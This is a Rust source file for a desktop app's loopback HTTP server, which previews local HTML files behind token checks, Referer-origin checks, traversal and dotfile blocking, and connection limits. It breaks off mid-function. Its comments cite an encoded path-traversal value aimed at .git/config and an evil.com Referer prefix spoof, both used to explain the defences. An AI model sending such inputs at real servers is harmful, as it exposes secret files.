//! 로컬 HTML 프리뷰 — 파일트리에서 우클릭한 `.html`을 앱 내장 브라우저에서 연다.
//!
//! ## 왜 루프백 HTTP 서버인가
//! macOS의 WKWebView(내장 브라우저의 네이티브 자식 webview)는 `file://`을 `loadRequest:`로
//! 못 띄운다(`loadFileURL:allowingReadAccessToURL:`가 필요한데 wry가 노출하지 않음). 게다가
//! 네이티브 경로의 `navigation_gate`(browser.rs)는 `file:`을 명시적 위협으로 차단한다. 반면
//! **`127.0.0.1` URL은 프론트의 `classifyMode`가 iframe 경로로 라우팅**해(browser.ts) React
//! `<iframe>`으로 렌더된다 — localhost dev 서버 프리뷰와 완전히 같은, 이미 검증된 경로다.
//! 그래서 파일과 그 형제 리소스를 루프백 HTTP로 흘려주고 그 URL을 브라우저 탭으로 연다.
//!
//! ## 서빙 루트 = 프리뷰 파일의 상위 폴더 (폴더별 포트)
//! 서버 루트를 파일의 **상위 폴더**로 잡으면 `./style.css`(상대)도, `/assets/app.js`(루트절대)도
//! 모두 그 폴더 기준으로 해석된다 — `python -m http.server`를 그 폴더에서 띄운 것과 동일한
//! 직관. path-prefix(`/{id}/...`) 방식은 루트절대 서브리소스를 놓치므로 쓰지 않는다. 폴더마다
//! 서버 하나를 띄우고 포트를 캐시한다(같은 폴더 재프리뷰는 재사용).
//!
//! ## 보안
//! - `127.0.0.1`에만 바인드, `GET`/`HEAD`만, 최초 문서는 **폴더별** 토큰(`?t=`) 필수 —
//!   원격 페이지가 루프백으로 레포 파일을 읽는 것을 막고, 프리뷰된 페이지가 자기 토큰을
//!   유출해도 다른 폴더 서버에는 쓰지 못한다.
//! - 서브리소스(`./style.css` 등)는 쿼리에 토큰이 없다 — **Referer의 출처가 이 서버 자신**
//!   이면 통과시킨다. 쿼리 토큰을 Referer에서 찾는 방식은 못 쓴다: WebKit은 문서가
//!   **cross-site iframe** 안에 있으면 Referer를 origin만 남기고 깎는데, 앱이 정확히 그
//!   구조(부모 `tauri://localhost` → 프리뷰 `127.0.0.1`)라 CSS/JS가 전부 403이 됐다.
//! - 서빙 루트는 등록된 프로젝트 레포 안의 실제 폴더로만 확정된다(mint 시 정규화+컨테인먼트).
//! - 요청 경로는 서빙 루트에 join·정규화 후 루트 밖(`..`·심볼릭)이면 거부하고, `.`으로
//!   시작하는 세그먼트(`.git`/`.env`/`.ssh` 등)는 무조건 404 — 프리뷰된 악성 HTML이
//!   비밀 파일을 읽어 유출하는 것을 막는다(숨김 html 프리뷰는 포기하는 트레이드오프).
//! - 커넥션은 read/write 타임아웃 + 요청 크기 상한(64KB) + 동시 수 상한 — 인증 이전
//!   단계에서 로컬 프로세스가 스레드/메모리를 고갈시키지 못하게 한다.

use std::collections::HashMap;
use std::io::{BufRead, BufReader, Read, Seek, SeekFrom, Write};
use std::net::TcpStream;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use percent_encoding::{percent_decode_str, utf8_percent_encode, AsciiSet, CONTROLS};
use tauri::State;
use uuid::Uuid;

use crate::commands::projects::project_path;
use crate::commands::tree::resolve_in_repo;
use crate::error::{ErrorCode, IpcError};
use crate::i18n::{text_files, text_tools};
use crate::state::AppState;

/// URL 경로 세그먼트에서 인코딩할 문자 — 비예약(unreserved) 밖은 전부. `/`?`#`&공백·한글 포함.
/// (RFC 3986 unreserved = ALPHA / DIGIT / `-` `.` `_` `~`)
const PATH_SEG: &AsciiSet = &CONTROLS
    .add(b' ')
    .add(b'\x22') // 큰따옴표 — 리터럴로 쓰면 scripts/i18n-remaining-rs.py가 문자열 시작으로 읽어 이후 판정이 뒤집힌다
    .add(b'#')
    .add(b'%')
    .add(b'/')
    .add(b'<')
    .add(b'>')
    .add(b'?')
    .add(b'`')
    .add(b'{')
    .add(b'}')
    .add(b'\\')
    .add(b'^')
    .add(b'|');

/// 유휴 종료까지의 시간 — 프리뷰를 열어 두고 코드를 고치는 왕복을 견디는 최소치.
const IDLE_SECS: u64 = 600;
/// 폐기·유휴 판정 주기 — 감시 스레드가 이 간격으로 깨어 본다. accept 지연과는 무관하다
/// (accept는 블로킹이다 — start_server 주석).
const JANITOR_TICK: Duration = Duration::from_secs(2);

/// 한 폴더를 서빙하는 루프백 서버 한 대.
pub struct ServerEntry {
    port: u16,
    token: String,
    /// false로 내리면 accept 폴링 루프가 다음 tick에 스스로 종료한다(리스너 drop → 포트 해제).
    /// 폐기(revoke_under)와 유휴 종료가 공유하는 단일 신호다.
    alive: Arc<AtomicBool>,
    /// 마지막 활동 시각(서버 시작 기준 경과 초). 스레드가 유휴 판정에 쓰고, **mint도 재사용 시
    /// 갱신한다** — 유휴 직전(599초) 서버를 재사용해 URL을 내준 직후 폴링 tick이 그것을 죽이면
    /// 프론트는 살아있다고 믿는 포트가 닫혀 연결 거부가 되기 때문이다(재사용=활동으로 센다).
    last_hit: Arc<AtomicU64>,
    /// last_hit의 기준점 — mint가 "지금"을 같은 단위로 기록하려면 필요하다.
    started: Instant,
}

/// 프리뷰 루프백 서버 레지스트리 — base 폴더(정규화된 절대경로) → 서버.
#[derive(Default)]
pub struct PreviewServers {
    ports: HashMap<PathBuf, ServerEntry>,
}

impl PreviewServers {
    /// 주어진 경로 하위를 서빙하는 서버를 모두 폐기한다(프로젝트 제거 시). 폴링 루프가 다음
    /// tick에 종료하며, 레지스트리 엔트리는 여기서 즉시 빼 다음 mint가 새 서버를 띄우게 한다.
    /// 반환값은 폐기한 서버 수(로깅·테스트용).
    pub fn revoke_under(&mut self, root: &Path) -> usize {
        let doomed: Vec<PathBuf> = self
            .ports
            .keys()
            .filter(|base| base.starts_with(root))
            .cloned()
            .collect();
        for base in &doomed {
            if let Some(e) = self.ports.remove(base) {
                e.alive.store(false, Ordering::Relaxed);
            }
        }
        doomed.len()
    }

    /// 죽은 엔트리(alive=false)를 걷어낸다 — mint 때 1회 훑는다. 반환값은 제거한 수(테스트용).
    ///
    /// 유휴 종료·리스너 오류로 끝난 서버의 엔트리는 **아무도 지우지 않는다**: 폴링 스레드는
    /// 레지스트리 락을 잡지 않는 설계(잡으면 종료 경로가 mint와 교착할 수 있다)라 alive만
    /// 내리고 사라진다. 그래서 프리뷰한 폴더 수만큼 맵이 단조 증가한다 — 엔트리 하나는
    /// 작지만(경로+토큰+Arc 2개) 오래 켜 두는 앱에서 회수 안 되는 누적은 그 자체가 결함이다.
    /// mint는 사용자 우클릭 빈도로만 일어나므로 여기서 전체를 훑는 비용은 무시할 수 있다.
    fn prune_dead(&mut self) -> usize {
        let before = self.ports.len();
        self.ports.retain(|_, e| e.alive.load(Ordering::Relaxed));
        before - self.ports.len()
    }
}

/// 파일트리 우클릭 → `.html`을 내장 브라우저에서 열 URL을 만든다.
/// `(project_id, rel_path)`만 받아 서버측에서 절대경로를 확정한다(run_executable과 같은 계약).
#[tauri::command]
pub fn preview_local_url(
    state: State<'_, AppState>,
    project_id: String,
    rel_path: String,
) -> Result<String, IpcError> {
    let repo = project_path(&state, &project_id)?;
    // 상위까지는 resolve_in_repo가 정규화·컨테인먼트를 보장한다. 최종 대상도 정규화해
    // 마지막 컴포넌트가 심볼릭 링크로 레포 밖을 가리키는 경우까지 막는다(읽기판 방어).
    let target = resolve_in_repo(&repo, &rel_path)?;
    let target = dunce::canonicalize(&target)
        .map_err(|_| IpcError::new(ErrorCode::NotFound, text_tools::preview_file_not_found()))?;
    let repo_canon = dunce::canonicalize(&repo)
        .map_err(|e| IpcError::new(ErrorCode::Io, text_tools::preview_repo_path_check_failed(&e)))?;
    if !target.starts_with(&repo_canon) {
        return Err(IpcError::new(ErrorCode::Io, text_tools::preview_path_outside_repo()));
    }
    if !target.is_file() {
        return Err(IpcError::new(ErrorCode::NotFound, text_tools::preview_file_not_found()));
    }

    // 서빙 루트 = 파일의 상위 폴더(이미 정규화됨). 파일은 그 루트의 최상위에 위치한다.
    let base = target
        .parent()
        .ok_or_else(|| IpcError::new(ErrorCode::Io, text_tools::preview_parent_folder_not_found()))?
        .to_path_buf();
    let file_name = target
        .file_name()
        .and_then(|s| s.to_str())
        .ok_or_else(|| IpcError::new(ErrorCode::Io, text_tools::preview_file_name_unreadable()))?
        .to_string();

    let (port, token) = ensure_server(&state, &base)?;
    let enc = utf8_percent_encode(&file_name, PATH_SEG).to_string();
    Ok(format!("http://127.0.0.1:{port}/{enc}?t={token}"))
}

/// 프로젝트 안에서 내장 브라우저로 **정적으로** 열 수 있는 `index.html` 들(트리 상대 `/` 경로) — 모아보기 칸 헤더의
/// 브라우저 버튼이 고른다(사용자 요청 2026-11-17). 얕은 것부터, 같은 깊이면 경로순.
///
/// 디스크를 직접 걷는다(`file_kinds` — gitignore 를 보지 않는다): 찾는 대상이 바로 gitignore 된 빌드 산출물
/// (`dist/`·`static/`)이다. 번들러 원본 템플릿은 뺀다 — `preview_local_url` 로 열면 빈 화면이다(`is_static_html_entry`).
#[tauri::command(async)]
pub async fn preview_static_pages(state: State<'_, AppState>, project_id: String) -> Result<Vec<String>, IpcError> {
    let repo = project_path(&state, &project_id)?;
    tokio::task::spawn_blocking(move || static_index_pages(&repo))
        .await
        .map_err(|e| IpcError::new(ErrorCode::Io, text_files::directory_read_task_failed(e)))?
        .map_err(|e| IpcError::new(ErrorCode::Io, text_files::directory_read_failed(e)))
}

/// 걷지 않는 폴더 — 숨김 폴더(`.next/server` 같은 프레임워크 내부 산출물·`.venv`·`.idea`)와 의존성·빌드 캐시.
/// `target/`(cargo·maven)은 수십만 파일이라 걷기만으로 16초가 들었다(2026-11-17 실측, gitpervisor·aipervisor).
fn static_page_skip_dir(name: &str) -> bool {
    name.starts_with('.') || matches!(name, "node_modules" | "__pycache__" | "target")
}

fn static_index_pages(repo: &Path) -> std::io::Result<Vec<String>> {
    let html = std::collections::HashSet::from(["html".to_string()]);
    let found = super::file_kinds::walk_files_by_ext_skipping(
        repo,
        &html,
        &std::collections::HashSet::new(),
        &static_page_skip_dir,
    )?;
    let mut pages: Vec<String> = found
        .files
        .into_iter()
        .map(|f| f.path)
        .filter(|p| p.rsplit('/').next().is_some_and(|n| n.eq_ignore_ascii_case("index.html")))
        .filter(|p| html_head(&repo.join(p)).is_some_and(|h| is_static_html_entry(&h)))
        .collect();
    pages.sort_by(|a, b| a.matches('/').count().cmp(&b.matches('/').count()).then_with(|| a.cmp(b)));
    Ok(outermost_sites(pages))
}

/// 이미 고른 페이지의 폴더 **아래** index.html 은 그 사이트의 하위 페이지다 — 빼고 사이트 입구만 남긴다. 테스트
/// 커버리지 보고서가 폴더마다 index.html 을 만들어 한 프로젝트에서 260개가 잡혔다(2026-11-17 실측, `coverage/lcov-report/**`).
/// `pages` 는 얕은 것부터 정렬돼 있어야 한다(바깥 사이트가 먼저 남는다).
fn outermost_sites(pages: Vec<String>) -> Vec<String> {
    let dir_of = |p: &str| p.rsplit_once('/').map_or(String::new(), |(d, _)| d.to_string());
    let mut kept: Vec<String> = Vec::new();
    for p in pages {
        let dir = dir_of(&p);
        let nested = kept.iter().any(|k| {
            let site = dir_of(k);
            site.is_empty() || dir.starts_with(&format!("{site}/"))
        });
        if !nested {
            kept.push(p);
        }
    }
    kept
}

/// 판정에 쓸 앞부분(64KB) — `<script>` 태그는 대개 앞에 있다. 못 읽으면 None(목록에서 빠진다).
/// 판정용으로만 읽으니 깨진 바이트는 대체 문자로 둔다(파일을 고쳐 쓰는 경로가 아니다).
fn html_head(path: &Path) -> Option<String> {
    let mut buf = Vec::new();
    std::fs::File::open(path).ok()?.take(64 * 1024).read_to_end(&mut buf).ok()?;
    Some(String::from_utf8_lossy(&buf).into_owned())
}

/// 이 `index.html` 을 그 폴더를 루트로 정적 서빙했을 때 페이지가 되는가. 번들러가 빌드 때 바꿔 끼우는 **원본 템플릿**만
/// 거른다 — Vite·Svelte·Vue 는 `<script src="/src/main.tsx">` 처럼 브라우저가 못 읽는 소스를 직접 부르고, CRA 의
/// `public/index.html` 은 `%PUBLIC_URL%` 자리표시자를 갖는다. 빌드 결과(`dist/index.html` — `/assets/*.js`)는 통과한다.
pub(crate) fn is_static_html_entry(html: &str) -> bool {
    let lower = html.to_ascii_lowercase();
    if lower.contains("%public_url%") {
        return false;
    }
    const SOURCE_EXTS: [&str; 7] = [".ts", ".tsx", ".jsx", ".mts", ".cts", ".vue", ".svelte"];
    !lower.match_indices("<script").any(|(at, _)| {
        let tag = &lower[at..lower[at..].find('>').map_or(lower.len(), |e| at + e)];
        script_src(tag).is_some_and(|src| {
            let path = src.split(['?', '#']).next().unwrap_or(src);
            SOURCE_EXTS.iter().any(|ext| path.ends_with(ext))
        })
    })
}

/// `<script …>` 여는 태그 안의 `src` 값(따옴표 있든 없든).
fn script_src(tag: &str) -> Option<&str> {
    let at = tag.match_indices("src").find(|(i, _)| {
        // `data-src`·`srcset` 같은 다른 속성 이름의 일부가 아니어야 한다.
        let before = tag[..*i].chars().last().is_some_and(|c| c.is_ascii_whitespace());
        before && tag[i + 3..].trim_start().starts_with('=')
    })?;
    let rest = tag[at.0 + 3..].trim_start().strip_prefix('=')?.trim_start();
    match rest.chars().next()? {
        q @ ('"' | '\'') => rest[1..].split(q).next(),
        _ => rest.split(|c: char| c.is_ascii_whitespace() || c == '>').next(),
    }
}

/// base 폴더를 서빙하는 서버를 확보한다 — 살아 있으면 재사용, 아니면 새로 띄운다.
///
/// HLS 폴백(hls.rs)도 같은 서버에 라우트를 얹으므로 여기서 공유한다. 미디어 파일의 상위 폴더는
/// 이미 프리뷰가 쓰는 base와 동일해서, 영상을 재생하던 서버가 그대로 재생목록도 내보낸다.
pub(crate) fn ensure_server(state: &AppState, base: &Path) -> Result<(u16, String), IpcError> {
    let mut reg = state.preview.lock().unwrap_or_else(|e| e.into_inner());
    // 죽은 엔트리를 먼저 회수한다 — 유휴 종료·리스너 오류로 끝난 서버가 남긴 스테일 엔트리는
    // 폴더를 옮겨 다닐수록 쌓이기만 한다(§prune_dead).
    reg.prune_dead();
    // 살아있는 서버만 재사용한다 — 유휴 종료된 서버가 남긴 스테일 엔트리는 없는 것으로 보고
    // 새로 띄운다(자기 치유). 덕분에 종료된 스레드가 레지스트리를 직접 건드릴 필요가 없다.
    // prune 뒤에도 이 필터는 남긴다 — 폴링 스레드가 prune과 get 사이에 alive를 내릴 수 있다.
    let reusable = reg
        .ports
        .get(base)
        .filter(|e| e.alive.load(Ordering::Relaxed))
        .map(|e| {
            // 재사용도 활동이다 — 갱신하지 않으면 유휴 임계에 걸친 서버를 내주고 곧바로
            // 스레드가 죽여 연결 거부가 된다.
            e.last_hit
                .store(e.started.elapsed().as_secs(), Ordering::Relaxed);
            (e.port, e.token.clone())
        });
    Ok(match reusable {
        Some(v) => v,
        None => {
            let token = Uuid::new_v4().simple().to_string();
            let entry = start_server(base.to_path_buf(), token.clone())?;
            let v = (entry.port, entry.token.clone());
            reg.ports.insert(base.to_path_buf(), entry); // 스테일 엔트리가 있으면 덮어쓴다
            v
        }
    })
}

/// base 폴더를 루트로 하는 루프백 서버를 띄운다.
///
/// accept는 **블로킹**이다. 예전에는 논블로킹 + 250ms 폴링이었는데, 커넥션 하나가 그 주기만큼을
/// 그냥 기다렸다 — 미디어는 keep-alive 없이 Range 요청마다 새 커넥션을 열기 때문에 재생 시작도
/// 탐색도 통째로 느려졌다(2026-09-23 실측: 64KB Range 왕복 중앙값 130ms, 파일 읽기는 1ms 미만).
///
/// 블로킹 accept를 쓰면서도 폐기(`alive=false`)·유휴 종료를 처리하려고 감시 스레드를 하나 둔다:
/// 그 스레드가 `JANITOR_TICK`마다 판정하고, 접어야 할 때 `alive`를 내린 뒤 **자기 포트로 커넥션을
/// 하나 던져** accept를 깨운다. 폐기된 서버가 그 사이 파일을 내주는 일은 없다 — `handle_conn`이
/// 시작에서 `alive`를 보고 503을 돌려준다.
fn start_server(base: PathBuf, token: String) -> Result<ServerEntry, IpcError> {
    let listener = std::net::TcpListener::bind(("127.0.0.1", 0))
        .map_err(|e| IpcError::new(ErrorCode::Io, text_tools::preview_server_start_failed(&e)))?;
    let port = listener
        .local_addr()
        .map_err(|e| IpcError::new(ErrorCode::Io, text_tools::preview_port_check_failed(&e)))?
        .port();
    let alive = Arc::new(AtomicBool::new(true));
    let last_hit = Arc::new(AtomicU64::new(0));
    let (t_alive, t_hit) = (alive.clone(), last_hit.clone());
    let t_token = token.clone(); // 스레드로 move할 사본 — 원본은 ServerEntry가 보관한다
    // 기준점을 스레드 밖에서 잡아 ServerEntry와 공유한다 — mint가 재사용 시 같은 단위로
    // last_hit을 갱신할 수 있어야 한다.
    let started = Instant::now();

    // 폐기·유휴 감시 — 판정이 서면 alive를 내리고 자기 포트로 연결해 accept를 깨운다.
    {
        let (j_alive, j_hit) = (alive.clone(), last_hit.clone());
        std::thread::Builder::new()
            .name("html-preview-idle".into())
            .spawn(move || loop {
                std::thread::sleep(JANITOR_TICK);
                let idle = started
                    .elapsed()
                    .as_secs()
                    .saturating_sub(j_hit.load(Ordering::Relaxed));
                // 폐기됐거나(프로젝트 제거) 유휴 임계를 넘었다 — 둘 다 "이 서버는 끝"이다.
                if j_alive.load(Ordering::Relaxed) && idle <= IDLE_SECS {
                    continue;
                }
                j_alive.store(false, Ordering::Relaxed);
                // 깨우기 커넥션. acceptor가 alive=false를 보고 그냥 접는다(핸들러도 안 띄운다).
                let _ = TcpStream::connect(("127.0.0.1", port));
                return;
            })
            .map_err(|e| IpcError::new(ErrorCode::Io, text_tools::preview_thread_spawn_failed(&e)))?;
    }

    std::thread::Builder::new()
        .name("html-preview".into())
        .spawn(move || {
            loop {
                match listener.accept() {
                    Ok((stream, _)) => {
                        // 폐기·유휴로 접는 길 — 감시 스레드가 깨우려고 던진 커넥션이 여기로 온다.
                        if !t_alive.load(Ordering::Relaxed) {
                            return; // 리스너가 drop되며 포트가 해제된다
                        }
                        t_hit.store(started.elapsed().as_secs(), Ordering::Relaxed);
                        let base = base.clone();
                        let token = t_token.clone();
                        let hit = t_hit.clone();
                        let al = t_alive.clone();
                        // 커넥션마다 워커 스레드 — 느린 요청이 다른 서브리소스 요청을 막지 않게.
                        let _ = std::thread::Builder::new()
                            .name("html-preview-conn".into())
                            .spawn(move || {
                                let _ = handle_conn(stream, &base, &token, port, &al, &hit, started);
                            });
                    }
                    Err(e) => {
                        // 리스너가 못 쓰게 됨(fd 고갈·커널 오류 등) — 스레드를 접는다.
                        // ⚠️ 반드시 alive를 내리고 나가야 한다. 안 내리면 레지스트리 엔트리는
                        // "살아있음"으로 남아 **다음 mint가 죽은 포트를 그대로 재사용**해 URL을
                        // 내주고, 브라우저는 연결 거부(빈 탭)를 본다 — 프리뷰가 영구히 고장난
                        // 것처럼 보이는데 재시작 말고는 복구 수단이 없다. 유휴 종료 경로는 이미
                        // 같은 이유로 alive를 내리고 있었고 이 경로만 빠져 있었다.
                        log::warn!("[preview] accept 실패 — 서버를 종료합니다: {e}");
                        t_alive.store(false, Ordering::Relaxed);
                        return;
                    }
                }
            }
        })
        .map_err(|e| IpcError::new(ErrorCode::Io, text_tools::preview_thread_spawn_failed(&e)))?;

    Ok(ServerEntry { port, token, alive, last_hit, started })
}

/// 동시 커넥션 상한 — 인증 이전 단계에서 스레드 고갈을 막는 안전판(프리뷰 페이지 하나의
/// 정상 서브리소스 로딩은 브라우저가 host당 6개 안팎으로 제한하므로 여유가 크다).
const MAX_CONNS: usize = 64;
static CONNS: AtomicUsize = AtomicUsize::new(0);
struct ConnGuard;
impl Drop for ConnGuard {
    fn drop(&mut self) {
        CONNS.fetch_sub(1, Ordering::Relaxed);
    }
}

/// 쿼리 문자열(`a=1&t=..`)에 t=token이 있는가.
fn has_token(query: &str, token: &str) -> bool {
    query.split('&').any(|kv| {
        kv.split_once('=')
            .map(|(k, v)| k == "t" && v == token)
            .unwrap_or(false)
    })
}

/// `Range: bytes=start-end` / `bytes=start-` 단일 범위 파싱 → (start, inclusive end).
/// 그 외 형태(suffix `-N`, 다중 범위)는 None — 호출부가 200 전체 응답으로 폴백한다(스펙 허용).
fn parse_range(value: &str, len: u64) -> Option<(u64, u64)> {
    let spec = value.trim().strip_prefix("bytes=")?;
    let (s, e) = spec.split_once('-')?;
    let start: u64 = s.trim().parse().ok()?;
    let end: u64 = match e.trim() {
        "" => len.saturating_sub(1),
        v => v.parse::<u64>().ok()?.min(len.saturating_sub(1)),
    };
    if start > end {
        return None;
    }
    Some((start, end))
}

/// 요청 경로(`/sub/dir/app.js` 등) → base 안의 실제 파일 경로. 탈출·비밀파일이면 None.
/// handle_conn에서 분리해 유닛테스트로 우회 경로를 봉쇄한다.
///
/// 각 `/`-분리 세그먼트를 퍼센트 디코드한 뒤, **디코드 결과가 단일 평문 컴포넌트가 아니면
/// 거부**한다 — `%2F`/`%5C`(경로 구분자), 절대경로, `..`, `.`을 한 번에 막는다. 이 검사가
/// 없으면 `src%2F..%2F.git%2Fconfig` 한 세그먼트가 디코드 시 `src/../.git/config`로 풀려
/// PathBuf::push가 여러 컴포넌트로 붙여 dotfile 차단을 우회한다. `.`으로 시작하는 세그먼트도
/// 거부해 `.git`/`.env` 등 비밀 파일 유출을 막는다(모듈 doc § 보안).
fn resolve_request_path(base: &Path, path_part: &str) -> Option<PathBuf> {
    let rel = path_part.trim_start_matches('/');
    let mut joined = base.to_path_buf();
    for seg in rel.split('/') {
        if seg.is_empty() || seg == "." {
            continue;
        }
        let decoded = percent_decode_str(seg).decode_utf8_lossy();
        // 구분자·절대·상위·dotfile 세그먼트를 전부 거부 — 단일 Normal 컴포넌트만 허용.
        if decoded.contains('/') || decoded.contains('\\') || decoded.starts_with('.') {
            return None;
        }
        let mut comps = Path::new(decoded.as_ref()).components();
        match (comps.next(), comps.next()) {
            (Some(std::path::Component::Normal(c)), None) => joined.push(c),
            _ => return None,
        }
    }
    // 정규화 후 base 안에 있는지 확인 — 심볼릭 이탈까지 차단. 없는 파일이면 정규화 실패 → None.
    let resolved = dunce::canonicalize(&joined).ok()?;
    if !resolved.starts_with(base) || !resolved.is_file() {
        return None;
    }
    Some(resolved)
}

/// HTML 응답 끝에 붙이는 스크립트 — iframe 안에서 누른 외부 링크를 앱 창에 알린다(받는 쪽 `usePreviewExternalLinks.ts`).
/// 앱은 출처가 다른 iframe 안의 클릭을 볼 수 없고, 샌드박스가 팝업을 막아 링크가 갈 곳이 없다.
/// 맨 앞이 아니라 **끝**에 붙인다 — doctype 앞에 무엇이 오면 페이지가 호환 모드로 그려진다. 버블 끝(window)에서 듣는 것은
/// 페이지가 직접 처리한 클릭(preventDefault)을 가로채지 않으려는 것이다.
const LINK_BRIDGE: &str = r#"<script>(()=>{document.currentScript.remove();if(parent===window)return;const f=e=>{if(e.defaultPrevented||e.button>1)return;const a=e.composedPath().find(n=>n instanceof HTMLAnchorElement||n instanceof HTMLAreaElement);if(!a||!/^(https?|mailto):$/.test(a.protocol)||a.origin===location.origin)return;e.preventDefault();parent.postMessage({type:"gpv-preview-external-link",url:a.href},{targetOrigin:"*",includeUserActivation:true})};addEventListener("click",f);addEventListener("auxclick",f)})()</script>"#;

/// 이 응답 끝에 붙일 것 — HTML 문서만. XHTML 은 루트 뒤에 무엇이 오면 XML 오류로 페이지가 통째로 안 뜨고,
/// UTF-16 문서에 ASCII 를 붙이면 끝에 깨진 글자가 보인다. 읽은 위치는 처음으로 되돌려 둔다.
fn link_bridge_for(file: &mut std::fs::File, ctype: &str) -> std::io::Result<&'static str> {
    if !ctype.starts_with("text/html") {
        return Ok("");
    }
    let mut bom = Vec::new();
    Read::by_ref(file).take(2).read_to_end(&mut bom)?;
    file.seek(SeekFrom::Start(0))?;
    Ok(if bom == [0xFF, 0xFE] || bom == [0xFE, 0xFF] { "" } else { LINK_BRIDGE })
}

/// 한 커넥션 처리 — 요청 라인/헤더를 읽고 base 안의 파일 하나를 응답한다. keep-alive 없음,
/// Range는 단일 범위만(WKWebView 미디어 재생에 필요).
fn handle_conn(
    stream: TcpStream,
    base: &Path,
    token: &str,
    port: u16,
    alive: &AtomicBool,
    last_hit: &AtomicU64,
    started: Instant,
) -> std::io::Result<()> {
    CONNS.fetch_add(1, Ordering::Relaxed);
    let _guard = ConnGuard;
    let mut stream = stream;
    if CONNS.load(Ordering::Relaxed) > MAX_CONNS {
        return write_status(&mut stream, 503, "Service Unavailable");
    }
    // 폐기된 서버(프로젝트 제거)로 들어온 잔여 커넥션 — 파일을 주지 않는다.
    if !alive.load(Ordering::Relaxed) {
        return write_status(&mut stream, 503, "Service Unavailable");
    }
    // 유휴 판정 갱신 — 서브리소스 요청까지 활동으로 세어 프리뷰 중 서버가 죽지 않게.
    last_hit.store(started.elapsed().as_secs(), Ordering::Relaxed);
    // 느린/멈춘 클라이언트가 워커 스레드를 영구 점유하지 못하게 — 루프백에서 10s는 충분.
    let _ = stream.set_read_timeout(Some(Duration::from_secs(10)));
    // 쓰기는 넉넉히 — 대용량 미디어 스트리밍 중 브라우저가 버퍼를 채우면 TCP 역압으로
    // 쓰기가 오래 블록되는 것이 **정상**이다(일시정지·선버퍼 완료). 30s는 1시간짜리 영상
    // 재생 중 커넥션을 상습적으로 끊었다. 끊겨도 브라우저가 Range로 재접속하므로 치명은
    // 아니지만, 서버 유휴 종료와 겹치면 미디어 오류로 번진다(§body 루프 주석).
    let _ = stream.set_write_timeout(Some(Duration::from_secs(120)));
    // 요청 라인+헤더 총량 64KB 상한 — 무제한 read_line로 메모리가 자라지 못하게.
    // try_clone 금지 — 상속되는 복제 소켓이 자식 종료 때 RST 를 낸다(`llm/relay.rs` handle_conn 주석).
    let mut reader = BufReader::new(&stream).take(64 * 1024);

    // 요청 라인: "GET /path?query HTTP/1.1"
    let mut request_line = String::new();
    if reader.read_line(&mut request_line)? == 0 {
        return Ok(());
    }

    // 헤더를 빈 줄까지 소비(본문은 무시). Referer(서브리소스 토큰 상속)와 Range만 캡처.
    let mut referer = String::new();
    let mut range_hdr = String::new();
    for _ in 0..100 {
        let mut line = String::new();
        if reader.read_line(&mut line)? == 0 {
            break;
        }
        if line == "\r\n" || line == "\n" {
            break;
        }
        if let Some((name, value)) = line.split_once(':') {
            if name.eq_ignore_ascii_case("referer") {
                referer = value.trim().to_string();
            } else if name.eq_ignore_ascii_case("range") {
                range_hdr = value.trim().to_string();
            }
        }
    }

    let mut parts = request_line.split_whitespace();
    let method = parts.next().unwrap_or("");
    let raw_target = parts.next().unwrap_or("");
    let head_only = match method {
        "GET" => false,
        "HEAD" => true,
        _ => return write_status(&mut stream, 405, "Method Not Allowed"),
    };

    // target 분해: "/path?query"
    let (path_part, query) = match raw_target.split_once('?') {
        Some((p, q)) => (p, q),
        None => (raw_target, ""),
    };

    // 인증 — 둘 중 하나면 통과.
    //  (1) 쿼리 토큰: 앱이 URL로 직접 넘긴 최초 문서 로드.
    //  (2) Referer의 **출처(origin)** 가 이 서버 자신: 우리가 서빙한 문서가 낸 서브리소스
    //      (css/js/img), CSS의 @import, 페이지 간 링크까지 전부 여기에 해당한다.
    //
    // (2)가 쿼리 토큰이 아니라 origin 비교인 이유(실측): WebKit은 문서가 **cross-site
    // iframe** 안에 있으면 서브리소스의 Referer를 origin만 남기고 깎는다. 앱은 부모가
    // tauri://localhost(dev는 localhost:*)이고 프리뷰는 127.0.0.1이라 정확히 그 상황이라,
    // Referer 쿼리에서 토큰을 찾던 이전 방식은 CSS/JS가 전부 403이 되어 스타일 없는 페이지가
    // 됐다. (부모도 127.0.0.1이면 same-site라 전체 URL이 와서 증상이 안 보인다 — 재현 함정.)
    //
    // 위협 모델: 원격 페이지가 루프백을 긁는 경우는 Referer가 자기 출처라 차단된다. 같은
    // 기계의 다른 프로세스는 Referer를 위조할 수 있으나, 애초에 포트도 자유롭게 탐색할 수
    // 있는 위치라 실익이 없다. 최초 문서는 여전히 토큰이 필요하고, dotfile 차단·폴더 단위
    // 스코프·유휴 종료가 함께 노출 면적을 좁힌다.
    let query_ok = has_token(query, token);
    let self_origin = format!("http://127.0.0.1:{port}/");
    // 끝의 '/'까지 포함해 비교한다 — "…:8941.evil.com/" 같은 접두사 위장을 막는다.
    let referer_ok = referer.starts_with(&self_origin);
    if !query_ok && !referer_ok {
        return write_status(&mut stream, 403, "Forbidden");
    }

    // HLS 폴백 라우트 — 웹뷰가 못 푸는 코덱을 그때그때 H.264로 구워 흘린다(hls.rs).
    // `/.hls/`로 시작하는 경로는 resolve_request_path가 어차피 거부하므로(dot 세그먼트 차단)
    // 레포 파일과 이름이 겹칠 수 없다. Content-Type은 라우트가 정해 준다 — `.ts`를 MIME 표에
    // 넣으면 TypeScript 소스를 서빙할 때 video/mp2t가 붙는다.
    let mut forced_ctype: Option<&'static str> = None;
    let resolved = if path_part.starts_with("/.hls/") {
        match super::hls::route(path_part, token) {
            super::hls::Route::Playlist(text) => {
                return write_inline(
                    &mut stream,
                    "application/vnd.apple.mpegurl",
                    text.as_bytes(),
                    head_only,
                );
            }
            super::hls::Route::Segment(p, ct) => {
                forced_ctype = Some(ct);
                p
            }
            super::hls::Route::NotFound => return write_status(&mut stream, 404, "Not Found"),
            super::hls::Route::Failed(msg) => {
                log::warn!("[hls] {path_part}: {msg}");
                return write_status(&mut stream, 500, "Internal Server Error");
            }
        }
    } else {
        // 요청 경로 → base 안의 실제 파일 (탈출·비밀파일 거부). 실패는 전부 404.
        match resolve_request_path(base, path_part) {
            Some(p) => p,
            None => return write_status(&mut stream, 404, "Not Found"),
        }
    };

    let mut file = match std::fs::File::open(&resolved) {
        Ok(f) => f,
        Err(_) => return write_status(&mut stream, 404, "Not Found"),
    };
    let len = file.metadata().map(|m| m.len()).unwrap_or(0);
    let ctype = forced_ctype.unwrap_or_else(|| content_type(&resolved));

